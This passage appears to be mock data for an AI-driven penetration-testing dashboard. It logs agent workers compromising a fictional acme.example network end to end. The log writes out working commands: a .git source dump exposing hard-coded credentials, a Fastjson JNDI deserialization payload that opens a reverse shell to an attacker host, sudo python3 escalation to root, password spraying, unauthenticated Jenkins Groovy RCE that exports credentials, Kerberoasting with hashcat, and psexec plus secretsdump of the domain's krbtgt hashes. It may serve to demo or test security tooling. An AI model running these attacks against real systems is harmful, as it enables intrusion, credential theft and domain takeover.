    summary: L("robots.txt 提到 /.git，先探测目录是否可下载，能拿源码就能白盒找注入点与硬编码密钥。","robots.txt mentions /.git — probe whether the directory is downloadable; with source we can white-box the injection points and hard-coded secrets.","В robots.txt есть /.git — проверим, скачивается ли каталог; с исходниками можно белым ящиком искать инъекции и секреты.","robots.txt に /.git 記載。ダウンロード可否を確認。ソースがあれば白色箱で注入点・ハードコード秘密を探せる。","robots.txt에 /.git 언급. 디렉터리 다운로드 가능 여부 확인. 소스 확보 시 화이트박스로 인젝션·시크릿 탐색."),
  },
  {
    seq: 311,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:27:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg1",
    summary: "curl -s -o /dev/null -w '%{http_code}' https://www.acme.example/.git/HEAD",
  },
  {
    seq: 312,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:27:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg1",
    summary: "200",
    detail: ".git 디렉터리에 외부에서 접근할 수 있다.",
  },
  {
    seq: 313,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:28:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg2",
    summary: "git-dumper https://www.acme.example/.git/ /tmp/acme && git -C /tmp/acme log --oneline | head",
  },
  {
    seq: 314,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:30:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg2",
    summary: L("还原 214 个文件；HEAD=main。config.php / db.php 在列。","Recovered 214 files; HEAD=main. config.php / db.php included.","Восстановлено 214 файлов; HEAD=main. config.php / db.php в списке.","214 ファイルを復元。HEAD=main。config.php / db.php を含む。","214개 파일 복원; HEAD=main. config.php·db.php 포함."),
    detail: "전체 백엔드 소스를 /tmp/acme에 복원했다.",
  },
  {
    seq: 315,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:34:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg3",
    summary: "grep -rniE 'password|pwd|secret|Data Source' /tmp/acme/config.php",
  },
  {
    seq: 316,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:34:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg3",
    summary: "$db_user='sa'; $db_pass='Acme@2021'; $db_host='10.10.10.30';",
    detail: "데이터베이스 비밀번호가 하드코딩되어 있고 host가 내부망 IP를 가리킨다 —— 내부망 공용으로 의심되는 자격 증명으로 기록한다.",
  },
  {
    seq: 317,
    worker: "workG",
    intent_id: "i6",
    ts: T("2026-07-25T20:36:00Z"),
    kind: "result",
    summary: L("源码泄露 + 硬编码 DB 凭据确认，凭据入图供后续内网复用。","Source disclosure and hard-coded DB credentials confirmed; credentials enter the graph for later internal reuse.","Утечка исходников и креды БД подтверждены; креды в графе для внутреннего переиспользования.","ソース漏洩とハードコードDB凭証を確認。凭証をグラフに入れ内部再利用へ。","소스 유출·하드코딩 DB 자격증명 확인. 그래프에 넣어 내부 재사용 대비."),
    input_tokens: 88000,
    output_tokens: 5200,
    cache_read_tokens: 60000,
    cache_write_tokens: 8000,
  },

  // work#6 · i7 shop 핑거프린트와 CVE 연관(done)
  {
    seq: 320,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:22:00Z"),
    kind: "thinking",
    summary: L("shop.acme.example 是自研电商，先指纹识别框架/组件版本，再对存在已知反序列化的组件下手。","shop.acme.example is a bespoke e-commerce app — fingerprint the framework/components first, then target ones with known deserialization flaws.","shop.acme.example — самописный магазин: сначала фингерпринт фреймворка и компонентов, затем цели с известными deserialization-дырами.","shop.acme.example は自社開発 EC。フレームワーク/コンポーネントを指紋識別し、既知デシリアライズ脆弱のあるものを狙う。","shop.acme.example은 자체 개발 쇼핑몰. 프레임워크/구성요소 지문 확인 후 알려진 역직렬화 취약 요소 공략."),
  },
  {
    seq: 321,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:24:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t6a",
    summary: "curl -si https://shop.acme.example/ | grep -iE 'x-powered-by|server|jsessionid'",
  },
  {
    seq: 322,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:24:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t6a",
    summary: "X-Powered-By: Servlet\nSet-Cookie: JSESSIONID=...",
    detail: "Java 기술 스택이며, JSON body를 받는 /api/import가 있다.",
  },
  {
    seq: 323,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:30:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t6b",
    summary:
      'curl -s -H \'Content-Type: application/json\' -d \'{"a":{"@type":"java.lang.AutoCloseable"}}\' https://shop.acme.example/api/import',
  },
  {
    seq: 324,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:31:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t6b",
    summary: L("报错栈含 com.alibaba.fastjson.JSONException（1.2.24）","The error stack contains com.alibaba.fastjson.JSONException (1.2.24)","Стектрейс содержит com.alibaba.fastjson.JSONException (1.2.24)","スタックに com.alibaba.fastjson.JSONException（1.2.24）","오류 스택에 com.alibaba.fastjson.JSONException(1.2.24)"),
    detail: "Fastjson 1.2.24 확인 —— JdbcRowSetImpl JNDI 인젝션 RCE에 해당.",
  },
  {
    seq: 325,
    worker: "work#6",
    intent_id: "i7",
    ts: T("2026-07-25T14:40:00Z"),
    kind: "result",
    summary: L("指纹命中 Fastjson 1.2.24，反序列化 RCE 面成立，交给利用意图。","Fingerprint matches Fastjson 1.2.24 — the deserialization RCE surface is confirmed; handed to an exploitation intent.","Отпечаток — Fastjson 1.2.24; поверхность deserialization RCE подтверждена, передано интенту эксплуатации.","指紋が Fastjson 1.2.24 に一致。デシリアライズRCE 面が成立し、悪用 intent へ引き継ぎ。","지문이 Fastjson 1.2.24 일치. 역직렬화 RCE 면 성립, 악용 의도로 인계."),
    input_tokens: 64000,
    output_tokens: 4100,
    cache_read_tokens: 42000,
    cache_write_tokens: 6000,
  },

  // work#7 · i8 역직렬화 RCE로 리버스 셸 확보(done, g3 증명)
  {
    seq: 330,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:12:00Z"),
    kind: "thinking",
    summary: L("起一个 JNDI/LDAP 恶意服务，让 shop 反连加载执行 payload，先 dnslog 验证出网，再落反弹 shell。","Stand up a malicious JNDI/LDAP service so shop connects back to load the payload — verify egress via dnslog first, then land a reverse shell.","Поднимем вредоносный JNDI/LDAP — shop подтянется за payload; сначала проверим исходящий канал через dnslog, затем reverse shell.","JNDI/LDAP 悪意サービスを立ち上げ、shop を逆接続させて payload をロード。まず dnslog で外向き通信を検証し、リバースシェルへ。","악성 JNDI/LDAP 서비스를 띄워 shop 역연결로 payload 로드. dnslog로 외부 통신 검증 후 리버스 셸."),
  },
  {
    seq: 331,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:15:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7a",
    summary: L("java -jar JNDIExploit.jar -i <vps> -l 1389 &  # 起 LDAP/HTTP 恶意服务","java -jar JNDIExploit.jar -i <vps> -l 1389 &  # start the LDAP/HTTP malicious service","java -jar JNDIExploit.jar -i <vps> -l 1389 &  # поднять LDAP/HTTP сервис","java -jar JNDIExploit.jar -i <vps> -l 1389 &  # LDAP/HTTP 悪意サービス起動","java -jar JNDIExploit.jar -i <vps> -l 1389 &  # LDAP/HTTP 악성 서비스 기동"),
  },
  {
    seq: 332,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:16:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7a",
    summary: "LDAP Server started on 1389, HTTP on 8180",
    detail: "악성 서비스 준비 완료.",
  },
  {
    seq: 333,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:20:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7b",
    summary:
      'curl -s -H \'Content-Type: application/json\' -d \'{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<vps>:1389/Basic/ReverseShell/<vps>/4444","autoCommit":true}\' https://shop.acme.example/api/import',
  },
  {
    seq: 334,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:21:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7b",
    summary: L("LDAP 收到请求 → 加载 ReverseShell → nc 监听收到连接","LDAP received a request → served ReverseShell → the nc listener caught the connection","LDAP получил запрос → отдал ReverseShell → nc поймал подключение","LDAP が要求を受信 → ReverseShell をロード → nc リスナーが接続を捕捉","LDAP 요청 수신 → ReverseShell 로드 → nc 리스너 연결 포착"),
    detail: "payload가 성공적으로 트리거됨.",
  },
  {
    seq: 335,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:24:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7c",
    summary: L("id; hostname -I  # 反弹 shell 内确认身份与网段","id; hostname -I  # confirm identity and subnets inside the reverse shell","id; hostname -I  # личность и подсети внутри reverse shell","id; hostname -I  # リバースシェル内で身元とセグメント確認","id; hostname -I  # 리버스 셸 내 신원·대역 확인"),
  },
  {
    seq: 336,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:24:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7c",
    summary: "uid=33(www-data) gid=33 groups=33\n10.0.20.15 10.10.10.15",
    detail: "www-data@dmz-web01이며 두 번째 NIC는 10.10.10.x —— DMZ에 진입했고 내부망에 맞닿아 있다.",
  },
  {
    seq: 337,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:30:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t7d",
    summary: "report_finding(Deserialization RCE, high)",
  },
  {
    seq: 338,
    worker: "work#7",
    intent_id: "i8",
    ts: T("2026-07-25T15:40:00Z"),
    kind: "result",
    summary: L("反序列化 RCE 拿到 www-data 反弹 shell，目标③立足点初步建立。","Deserialization RCE landed a www-data reverse shell — foothold ③ is tentatively established.","Deserialization RCE дал reverse shell www-data — плацдарм ③ предварительно установлен.","デシリアライズRCEで www-data のリバースシェルを取得。目標③の足がかりを暫定確保。","역직렬화 RCE로 www-data 리버스 셸 확보, 목표 ③ 거점 임시 확립."),
    input_tokens: 132000,
    output_tokens: 8600,
    cache_read_tokens: 90000,
    cache_write_tokens: 12000,
  },

  // work#8 · i9 거점 권한 상승(done)
  {
    seq: 340,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:02:00Z"),
    kind: "thinking",
    summary: L("www-data 权限有限，先做本地信息收集找提权点：sudo 配置、SUID、内核版本。","www-data has limited rights — start local recon for escalation points: sudo config, SUID, kernel version.","У www-data мало прав — локальная разведка точек повышения: sudo, SUID, ядро.","www-data は権限が限定的。sudo 設定・SUID・カーネル版などローカル情報収集から。","www-data 권한 제한. sudo 설정·SUID·커널 버전 등 로컬 수집부터."),
  },
  {
    seq: 341,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:05:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t8a",
    summary: "sudo -n -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null | head",
  },
  {
    seq: 342,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:05:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t8a",
    summary: "User www-data may run: (ALL) NOPASSWD: /usr/bin/python3",
    detail: "sudo 허용 목록에 python3가 있고 비밀번호도 필요 없음 —— 바로 권한 상승 가능.",
  },
  {
    seq: 343,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:10:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t8b",
    summary: "sudo python3 -c 'import os;os.setuid(0);os.system(\"id\")'",
  },
  {
    seq: 344,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:10:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t8b",
    summary: "uid=0(root) gid=0(root) groups=0(root)",
    detail: "root로 권한 상승 완료.",
  },
  {
    seq: 345,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:14:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t8c",
    summary: "report_finding(Privilege Escalation, high)",
  },
  {
    seq: 346,
    worker: "work#8",
    intent_id: "i9",
    ts: T("2026-07-25T16:20:00Z"),
    kind: "result",
    summary: L("本地提权 root 完成，立足点稳固；准备以其为 pivot 打内网。","Local escalation to root complete — the foothold is solid; preparing to pivot internally.","Локальное повышение до root завершено — плацдарм прочен; готовим pivot внутрь.","ローカル root 昇格が完了し足がかりは安定。内部 pivot の準備。","로컬 root 승격 완료, 거점 안정. 내부 pivot 준비."),
    input_tokens: 74000,
    output_tokens: 4700,
    cache_read_tokens: 50000,
    cache_write_tokens: 7000,
  },

  // work#9 · i10 내부망 호스트 발견(done)
  {
    seq: 350,
    worker: "work#9",
    intent_id: "i10",
    ts: T("2026-07-25T20:32:00Z"),
    kind: "thinking",
    summary: L("立足点直连 10.10.10.0/24，用 fscan/内网扫描做主机与端口发现，圈定域控与高价值主机。","The foothold reaches 10.10.10.0/24 directly — run fscan/internal scanning for host & port discovery and pin down the DC and high-value hosts.","Плацдарм видит 10.10.10.0/24 напрямую — fscan/внутреннее сканирование для обнаружения хостов, поиск DC и ценных машин.","足がかりから 10.10.10.0/24 へ直達。fscan/内部走査でホスト・ポート発見、ドメコンと高価値ホストを特定。","거점에서 10.10.10.0/24 직접 도달. fscan/내부 스캔으로 호스트·포트 발견, DC·고가치 호스트 지정."),
  },
  {
    seq: 351,
    worker: "work#9",
    intent_id: "i10",
    ts: T("2026-07-25T20:36:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t9a",
    summary: "./fscan -h 10.10.10.0/24 -np -nobr 2>&1 | tail -n 30",
  },
  {
    seq: 352,
    worker: "work#9",
    intent_id: "i10",
    ts: T("2026-07-25T20:55:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t9a",
    summary: "DC01(10.10.10.10) 88/389/445\nFS01(10.10.10.5) 445\nJENKINS(10.10.10.20) 8080",
    detail: "도메인 컨트롤러 DC01, 파일 서버 FS01, 내부 Jenkins를 특정했다.",
  },
  {
    seq: 353,
    worker: "work#9",
    intent_id: "i10",
    ts: T("2026-07-25T21:00:00Z"),
    kind: "result",
    summary: L("内网主机发现完成，3 台高价值目标入图。","Internal host discovery complete — 3 high-value targets entered the graph.","Обнаружение внутренних хостов завершено — 3 ценных цели в графе.","内部ホスト発見が完了し、高価値標的 3 台をグラフへ登録。","내부 호스트 발견 완료, 고가치 표적 3대 그래프 등록."),
    input_tokens: 82000,
    output_tokens: 5100,
    cache_read_tokens: 56000,
    cache_write_tokens: 8000,
  },

  // work#10 · i11 내부망 자격 증명 재사용(running)
  {
    seq: 360,
    worker: "work#10",
    intent_id: "i11",
    ts: T("2026-07-26T03:42:00Z"),
    kind: "thinking",
    summary: L("源码泄露的 sa/Acme@2021 是 DB 口令，企业常见口令复用。对 DC01/FS01/JENKINS 做密码喷洒。","The sa/Acme@2021 from the source is a DB password — password reuse is common in enterprises. Spray it at DC01/FS01/JENKINS.","sa/Acme@2021 из исходников — пароль БД, переиспользование типично. Spray по DC01/FS01/JENKINS.","漏洩した sa/Acme@2021 は DB パスワード。企業では使い回しが一般的。DC01/FS01/JENKINS へスプレー。","유출된 sa/Acme@2021은 DB 암호, 기업 재사용 흔함. DC01/FS01/JENKINS 스프레이."),
  },
  {
    seq: 361,
    worker: "work#10",
    intent_id: "i11",
    ts: T("2026-07-26T03:44:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t10a",
    summary: "crackmapexec smb 10.10.10.5 10.10.10.10 -u sa -p 'Acme@2021'",
  },
  {
    seq: 362,
    worker: "work#10",
    intent_id: "i11",
    ts: T("2026-07-26T03:44:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t10a",
    summary: L("FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] 认证失败","FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] authentication failed","FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] сбой аутентификации","FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] 認証失敗","FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] 인증 실패"),
    detail: "FS01에서 sa 비밀번호 재사용에 성공했고 관리자 권한이 있음. DC01은 통하지 않음.",
  },
  {
    seq: 363,
    worker: "work#10",
    intent_id: "i11",
    ts: T("2026-07-26T03:50:00Z"),
    kind: "thinking",
    summary: L("FS01 已拿下，正在枚举共享目录寻找更多凭据和敏感文件……","FS01 is taken — enumerating shares for more credentials and sensitive files…","FS01 взят — перечисляем шары в поиске кредов и чувствительных файлов…","FS01 を確保し、共有を列挙して追加の凭証・機微ファイルを探索中……","FS01 장악, 공유 열거로 추가 자격증명·민감 파일 탐색 중……"),
  },

  // work#11 · i12 Jenkins 미인증 RCE(done)
  {
    seq: 370,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:32:00Z"),
    kind: "thinking",
    summary: L("JENKINS 8080 直接可访问，先看 /script 控制台是否需要认证。","JENKINS 8080 is directly reachable — check whether the /script console needs authentication.","JENKINS 8080 доступен напрямую — проверим, требует ли консоль /script аутентификации.","JENKINS 8080 に直接到達可。/script コンソールの認要否を確認。","JENKINS 8080 직접 접근 가능. /script 콘솔 인증 필요 여부 확인."),
  },
  {
    seq: 371,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:35:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11a",
    summary: "curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
  },
  {
    seq: 372,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:35:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11a",
    summary: "200",
    detail: "Script Console에 로그인 없이 접근할 수 있다.",
  },
  {
    seq: 373,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:40:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11b",
    summary: "curl -s -d 'script=println+\"whoami\".execute().text' http://10.10.10.20:8080/scriptText",
  },
  {
    seq: 374,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:40:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11b",
    summary: "nt authority\\system",
    detail: "Groovy가 SYSTEM 권한으로 실행된다.",
  },
  {
    seq: 375,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:44:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11c",
    summary: L("curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # 导出 Jenkins 凭据库","curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # export the Jenkins credential store","curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # выгрузка хранилища Jenkins","curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # Jenkins 凭証ストア抽出","curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # Jenkins 자격증명 저장소 내보내기"),
  },
  {
    seq: 376,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:45:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11c",
    summary: "acme\\svc_deploy : Deploy@Acme2024\nacme\\svc_build : Build#2023!",
    detail: "도메인 서비스 계정 두 개의 평문 비밀번호를 추출했다.",
  },
  {
    seq: 377,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:48:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t11d",
    summary: "report_finding(Unauthenticated RCE, high)",
  },
  {
    seq: 378,
    worker: "work#11",
    intent_id: "i12",
    ts: T("2026-07-25T21:50:00Z"),
    kind: "result",
    summary: L("Jenkins 未授权 RCE 确认，并导出两个域服务账号凭据。","Unauthenticated Jenkins RCE confirmed; two domain service-account credentials exported.","Неавторизованный RCE Jenkins подтверждён; экспортированы креды двух сервисных УЗ.","Jenkins 無認証 RCE を確認し、ドメインサービスアカウントの凭証を 2 件抽出。","Jenkins 무인증 RCE 확인, 도메인 서비스 계정 자격증명 2개 추출."),
    input_tokens: 96000,
    output_tokens: 6200,
    cache_read_tokens: 64000,
    cache_write_tokens: 9500,
  },

  // work#12 · i13 Kerberoasting（done）
  {
    seq: 380,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T22:42:00Z"),
    kind: "thinking",
    summary: L("用 svc_deploy 凭据做域认证，然后 GetUserSPNs 请求可 Kerberoast 的服务账号 TGS。","Authenticate to the domain with svc_deploy, then GetUserSPNs to request TGS tickets of Kerberoastable service accounts.","Аутентификация в домене через svc_deploy, затем GetUserSPNs за TGS Kerberoastable-аккаунтов.","svc_deploy 凭証でドメイン認証し、GetUserSPNs で Kerberoast 可能なサービスアカウントの TGS を要求。","svc_deploy 자격증명으로 도메인 인증, GetUserSPNs로 Kerberoast 가능 계정 TGS 요청."),
  },
  {
    seq: 381,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T22:50:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12a",
    summary: "impacket-GetUserSPNs acme.local/svc_deploy:'Deploy@Acme2024' -dc-ip 10.10.10.10 -request",
  },
  {
    seq: 382,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T22:52:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12a",
    summary: "svc_sql  MSSQLSvc/db01.acme.local:1433  $krb5tgs$23$*svc_sql$...",
    detail: "svc_sql의 TGS 티켓 확보(Kerberos RC4).",
  },
  {
    seq: 383,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T23:10:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12b",
    summary: "hashcat -m 13100 tgs.hash rockyou.txt --force",
  },
  {
    seq: 384,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T23:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12b",
    summary: "$krb5tgs$23$*svc_sql$...:Sql@2020",
    detail: "8분 만에 비밀번호 Sql@2020을 크랙했다.",
  },
  {
    seq: 385,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T23:19:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t12c",
    summary: "report_finding(Kerberoasting, high)",
  },
  {
    seq: 386,
    worker: "work#12",
    intent_id: "i13",
    ts: T("2026-07-25T23:20:00Z"),
    kind: "result",
    summary: L("Kerberoasting 破出 svc_sql 口令，入图供域控攻击使用。","Kerberoasting cracked svc_sql's password; it enters the graph for the DC attack.","Kerberoasting вскрыл пароль svc_sql — в граф для атаки на контроллер домена.","Kerberoasting で svc_sql のパスを解読。ドメコントローラ攻撃向けにグラフへ登録。","Kerberoasting으로 svc_sql 암호 크랙, DC 공격용으로 그래프 등록."),
    input_tokens: 108000,
    output_tokens: 6800,
    cache_read_tokens: 72000,
    cache_write_tokens: 10000,
  },

  // work#13 · i14 도메인 컨트롤러 DC01 장악(done, g4 증명)
  {
    seq: 390,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-25T23:52:00Z"),
    kind: "thinking",
    summary: L("svc_deploy 来自 Jenkins 凭据库，先查组成员资格——若属于 Domain Admins 就可直接 psexec DC01。","svc_deploy came from the Jenkins credential store — check group membership first; if it is in Domain Admins, psexec DC01 directly.","svc_deploy из хранилища Jenkins — сначала проверим группы; если Domain Admins, psexec DC01 сразу.","svc_deploy は Jenkins 凭証ストア由来。まずグループ所属を確認——Domain Admins なら psexec で DC01 を直接。","svc_deploy는 Jenkins 저장소 출신. 그룹 소속 먼저 확인 - Domain Admins면 psexec로 DC01 직행."),
  },
  {
    seq: 391,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-25T23:55:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13a",
    summary: "net rpc group members 'Domain Admins' -U 'acme.local/svc_deploy%Deploy@Acme2024' -S 10.10.10.10",
  },
  {
    seq: 392,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-25T23:55:05Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13a",
    summary: "ACME\\Administrator\nACME\\svc_deploy",
    detail: "svc_deploy는 Domain Admins의 구성원이다.",
  },
  {
    seq: 393,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:00:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13b",
    summary: "impacket-psexec acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10",
  },
  {
    seq: 394,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:00:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13b",
    summary: "C:\\Windows\\system32> whoami\nnt authority\\system",
    detail: "SYSTEM 권한으로 도메인 컨트롤러 DC01에 로그인했다.",
  },
  {
    seq: 395,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:05:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13c",
    summary: "impacket-secretsdump acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10 -just-dc",
  },
  {
    seq: 396,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:10:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13c",
    summary: "Administrator:500:aad3b435...:::  krbtgt:502:aad3b435...:::",
    detail: "도메인 전체 NTLM 해시(krbtgt 포함)를 내보냈으며, 골든 티켓을 만들어 지속적으로 제어할 수 있다.",
  },
  {
    seq: 397,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:15:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t13d",
    summary: "report_finding(Domain Compromise, high)",
  },
  {
    seq: 398,
    worker: "work#13",
    intent_id: "i14",
    ts: T("2026-07-26T00:20:00Z"),
    kind: "result",
    summary: L("域控 DC01 拿下，secretsdump 导出全域哈希，靶标达成。","DC01 taken — secretsdump exported the whole domain's hashes. Objective achieved.","DC01 взят — secretsdump выгрузил хеши всего домена. Цель достигнута.","DC01 を攻略し secretsdump でドメイン全体のハッシュを抽出。標的達成。","DC01 장악, secretsdump로 도메인 전체 해시 추출, 표적 달성."),
    input_tokens: 144000,
    output_tokens: 9200,
    cache_read_tokens: 96000,
    cache_write_tokens: 14000,
  },

  // 메인 agent(human-in-the-loop 대화)
  { seq: 70, worker: "mainagent", ts: T("2026-07-26T03:18:00Z"), kind: "user", summary: L("后台先从哪切入？","Where do we start with the admin panel?","С чего начнём админку?","管理画面はどこから入る？","관리자는 어디부터 들어가지?") },
  {
    seq: 71,
    worker: "mainagent",
    ts: T("2026-07-26T03:18:06Z"),
    kind: "text",
    summary:
      L("admin.acme.example 是 Element-UI 后台，无验证码、无速率限制。建议先默认口令表(admin/admin123)再上字典。我已注入一条高优意图给 work agent。","admin.acme.example is an Element-UI admin panel with no captcha and no rate limiting. Suggest the default credential list first (admin/admin123), then a dictionary. I've injected a high-priority intent to the work agent.","admin.acme.example — панель на Element-UI без капчи и лимитов. Сначала список дефолтных паролей (admin/admin123), затем словарь. Воркеру отправлен высокоприоритетный интент.","admin.acme.example は Element-UI の管理画面。CAPTCHA もレート制限もなし。既定パスリスト（admin/admin123）→辞書の順を推奨。work agent へ高優先度 intent を注入済み。","admin.acme.example은 Element-UI 관리자로 CAPTCHA·속도 제한 없음. 기본 암호 목록(admin/admin123) 먼저, 이후 사전 권장. work 에이전트에 고우선 intent 주입 완료."),
  },
  { seq: 72, worker: "mainagent", ts: T("2026-07-26T03:52:00Z"), kind: "user", summary: L("拿到后台了，接下来重点？","We have the admin panel — what's the focus next?","Админка наша — что дальше?","管理画面を確保。次の重点は？","관리자 확보. 다음 중점은?") },
  {
    seq: 73,
    worker: "mainagent",
    ts: T("2026-07-26T03:52:08Z"),
    kind: "text",
    summary:
      L("目标②是读用户敏感数据：并行推进「后台用户接口枚举」与「API IDOR」。注意批量导出会触发拦截规则，需要你审批放行。","Objective ② is reading user-sensitive data: advancing \"admin endpoint enumeration\" and \"API IDOR\" in parallel. Note that bulk export trips intercept rules — your approval is required to proceed.","Цель ② — чтение чувствительных данных пользователей: параллельно идут «перечисление админ-эндпоинтов» и «API IDOR». Массовый экспорт заденет правила перехвата — потребуется ваше одобрение.","目標②はユーザー機微データの読み取り：「管理 API 列挙」と「API IDOR」を並行推進。一括エクスポートは拦截ルールに触れるため、あなたの承認が必要です。","목표 ②는 사용자 민감 데이터 읽기: '관리 API 열거'와 'API IDOR'를 병행 추진. 일괄 내보내기는 차단 규칙에 걸려 귀하의 승인이 필요합니다."),
  },
  {
    seq: 400,
    worker: "mainagent",
    ts: T("2026-07-26T04:00:00Z"),
    kind: "user",
    summary: L("shell 拿到了，下一步怎么打？","Got the shell — what's the next move?","Шелл есть — следующий шаг?","シェルを取った。次はどう攻める？","셸 확보. 다음은 어떻게 치지?"),
  },
  {
    seq: 401,
    worker: "mainagent",
    ts: T("2026-07-26T04:00:10Z"),
    kind: "text",
    summary:
